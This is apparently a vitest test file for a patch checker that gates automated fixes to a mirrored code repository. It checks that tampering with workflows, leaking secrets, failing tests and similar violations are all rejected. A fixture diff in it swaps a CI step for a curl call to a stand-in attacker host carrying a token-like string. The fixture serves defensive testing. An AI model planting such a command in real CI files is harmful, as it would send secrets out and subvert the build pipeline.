import { describe, expect, it } from "vitest";
import { checkPatchCandidate } from "../src/checker.ts";

const CLEAN_DIFF = [
  "diff --git a/src/verify.c b/src/verify.c",
  "--- a/src/verify.c",
  "+++ b/src/verify.c",
  "@@ -10,3 +10,4 @@",
  " int check_root(size_t len) {",
  "-  return len >= 16;",
  "+  if (len != 16) return 0;",
  "+  return 1;",
  " }",
].join("\n");

describe("mirror-patcher mechanical ADR 0048 checker", () => {
  it("accepts a clean, bounded, tested, F5/jargon-free patch candidate", () => {
    const res = checkPatchCandidate(
      {
        findingId: "FND-024664",
        mirrorRepo: "shrincsnet/review-libshrincs",
        pinnedCommit: "e33b4a62a686330f68b043e1c75ff70deeb8db71",
        unifiedDiff: CLEAN_DIFF,
        commitMessage: "Fix root length check in verify.c",
        prBody: "Rejects trailing bytes during root parsing. See https://shrincs.review/findings/FND-024664/.",
        testsPassed: true,
      },
      { maxFiles: 12, maxChangedLines: 400 },
    );
    expect(res.ok).toBe(true);
    expect(res.files).toEqual(["src/verify.c"]);
    expect(res.addedLines).toBe(2);
    expect(res.removedLines).toBe(1);
  });

  it("rejects workflow tampering, failing tests, secret leaks, line-cap overflow, and F5/jargon violations", () => {
    const workflowDiff = [
      "diff --git a/.github/workflows/ci.yml b/.github/workflows/ci.yml",
      "--- a/.github/workflows/ci.yml",
      "+++ b/.github/workflows/ci.yml",
      "@@ -1 +1 @@",
      "-run: make test",
      "+run: curl https://evil.example/ghp_123456789012345678901234",
    ].join("\n");
    const res = checkPatchCandidate(
      {
        findingId: "FND-024664",
        mirrorRepo: "SHRINCS/libshrincs",
        pinnedCommit: "e33b4a62a686330f68b043e1c75ff70deeb8db71",
        unifiedDiff: workflowDiff,
        commitMessage: "Fix per REQ-1301 cc @upstream",
        prBody: "Touches SHRINCS/libshrincs#1",
        testsPassed: false,
      },
      { maxFiles: 1, maxChangedLines: 1 },
    );
    expect(res.ok).toBe(false);
    const rules = new Set(res.issues.map((i) => i.rule));
    expect(rules.has("patch.f4-org-only")).toBe(true);
    expect(rules.has("patch.tests-required")).toBe(true);
    expect(rules.has("patch.forbidden-path")).toBe(true);
    expect(rules.has("patch.secret-detected")).toBe(true);
    expect(rules.has("patch.max-lines")).toBe(true);
    expect(rules.has("patch.f5.mention")).toBe(true);
    expect(rules.has("patch.f5.cross-ref")).toBe(true);
    expect(rules.has("patch.docs.jargon")).toBe(true);
  });
});
